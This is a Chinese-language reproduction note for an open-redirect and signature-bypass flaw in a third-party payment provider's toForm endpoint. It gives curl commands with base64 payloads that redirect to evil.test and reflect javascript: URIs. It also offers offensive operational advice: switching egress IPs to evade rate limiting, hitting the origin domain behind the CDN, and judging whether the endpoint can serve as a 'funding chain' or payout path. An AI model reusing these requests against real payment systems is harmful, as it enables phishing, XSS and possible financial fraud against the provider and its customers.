## 用途
第三方聚合支付商（templateplatformN517 系，独立写入口域名）的 `/payment_platform/form/toForm` 是一个「表单回跳页」，实际行为是：读 `paymentData`(base64 JSON) 里的 `qrcode` 字段并原样 302。它 **不鉴权、不验签、不校验订单归属**，因此构成开放重定向；顺带订正「toForm 能建单」的误判——以后规划资金链路时不要从这里推进。

## 前置条件
- 出网可达支付商写入口域（本例经代理出口）。
- 无需登录态 / Cookie / 会话。
- 无需有效签名（该接口不验签）。
- 需要「payResult 键集」：从任意一次在商户侧下单的响应回体取（如站点 `addOnlinePayOrder` 返回的 payResult 字段集合）。**只提交 paymentData 单字段会 HTTP 200 不跳转**，必须带齐键集才触发 302。

## 复现步骤与请求

### 1) 基线：任意 URL 原样 302（证明开放重定向）
```bash
PAYLOAD=$(printf '%s' '{"qrcode":"https://evil.test/a"}' | base64 -w0)
curl -sk -i -X POST 'https://<写入口域>/payment_platform/form/toForm' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data "<照抄 payResult 的全部键>&paymentData=${PAYLOAD}"
# 期望：HTTP/2 302
# location: https://evil.test/a
```

### 2) 变体：协议相对 URL 与 javascript: 伪协议
```bash
# qrcode = //evil.test/c → 302 location: http://evil.test/c
# qrcode = javascript:alert(1) → 302 location: javascript:alert(1)
# qrcode = http://127.0.0.1:8080/x → 原样反射
```
> 伪协议被原样吐进 Location：若前端有人把该跳转结果再赋给 `location.href`（前端 output encoding 校验缺失场景），可升级为 XSS / 钓鱼跳转。

### 3) 对照：不验签
- `sign=000...0` 或直接删掉 postData 字段 → 仍 302 到同一 location ⇒ 不验签。

### 4) 关键订正：toForm 不建单 / 不落库
```bash
# 提交一个「新」单号（带重算的合法 sign），例：
# mchOrderNo=OPEPRB02310336&amount=100&sign=重算
# 结果：仍 302，但 location 仍旧是原单固定 payUrl（token 形如 1794237866）
# 随后用查询 API 查该新单号：
# query → {"code":"611","msg":"订单不存在"}
```
⇒ 302 只是**静态回显原有 qrcode**，并非「根据单号建单成功」。对既有 fact#7182「toForm 已还原真实建单契约 / 302=建单成功」的结论予以订正：该接口不承载建单，资金链路入口不在 toForm。

## 判据（成立条件）
- 任意 qrcode URL / `//host/path` / `javascript:` 被逐字节写入 `Location` ⇒ 开放重定向成立（含伪协议反射）。
- 篡改 sign / 缺 postData 仍跳转 ⇒ 无签名校验成立。
- 新单号提交后查询回 `code:611 订单不存在` ⇒ 不建单/不落库，302 仅为回显。

## 失败/常见原因
- **只发了 paymentData 一个字段** → HTTP 200 不跳转。必须带齐 payResult 键集（字段名以商户侧下单响应为准）。
- 网关按出口 IP 短期限流（同类域曾见 `code:105`） → 换干净出口重试。
- 在 CF 前端域而非写入口源站上打 → 路径可能 `code:103 接口不存在`；确认打到的是写入口源站域名。
- 期望它建单/能推进入账 → 结构性不成立，别在这条路上继续投（见第 4 步）。

## 影响与定级
- 无鉴权开放重定向 + 伪协议反射：medium（可用于钓鱼/信任域跳转，若前端配合可致 XSS）。
- 不是资金链路入口（不建单/不落库），不能作为打款路径。